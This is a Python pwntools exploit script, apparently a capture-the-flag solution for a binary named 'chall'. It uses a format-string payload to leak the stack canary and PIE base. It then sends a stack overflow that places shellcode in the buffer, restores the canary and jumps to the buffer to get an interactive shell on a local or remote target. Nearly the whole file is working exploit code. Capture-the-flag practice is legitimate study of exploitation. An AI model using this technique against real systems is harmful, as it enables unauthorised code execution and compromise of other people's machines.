from pwn import *

context.terminal = ["wt.exe", "-w", "0", "sp", "-p", "Kali Linux", "--", "wsl", "-d", "kali-linux", "--cd"] + [os.getcwd()]
context.encoding = "utf-8"

def start(argv=None, *a, local=None, remote=None, debug=None, **kw):
    argv = argv or [exe.path]
    local, remote, debug = local or {}, remote or {}, debug or {}

    if args.LOCAL and args.GDB:
        p = gdb.debug(argv, gdbscript=gdbscript, *a, **debug, **kw)
    elif args.LOCAL:
        p = process(argv, *a, **local, **kw)
    else:
        p = connect(host, port, *a, **remote, **kw)
    if args.GDB and not args.LOCAL:
        pid = int(subprocess.check_output(["pgrep", "chall"]))
        sysroot = f"/proc/{pid}/root"
        attach(pid, gdbscript=gdbscript, sysroot=sysroot, exe="chall", *a, **debug, **kw)

    return p

gdbscript = """
b Write_Text_for_Your_Friends_GF
c
"""

host, port = args.HOST or "localhost", args.PORT or 1337
exe = context.binary = ELF(args.EXE or "./chall", False)


p = start()

leak_payload = b'%23$p|%51$p'

main_addr = exe.sym['main']
log.info(f"main addr : {hex(main_addr)}")

p.recvuntil("FLIRT WORDS: ")
buf_addr = int(p.recvline().strip(), 16)
log.info(f'buf addr : {buf_addr}')

p.sendline(leak_payload)
p.recvuntil("GIRL FRIEND'S >> ")
leak = p.recvline().strip().split(b"|")
# log.info(f"leak : {leak}")

pie = int(leak[1], 16) - main_addr
exe.address = pie
log.info(f"pie : {hex(exe.address)}")

canary = int(leak[0] ,16)
log.info(f'canary : {hex(canary)}')

shellcode = asm(shellcraft.sh())

paylaod = shellcode.ljust(136, b'a')
paylaod += p64(canary)
paylaod += p64(0)
paylaod += p64(buf_addr)

p.sendlineafter("[!] COME ON MORE CONFESSIONS >> ", paylaod)

p.interactive()
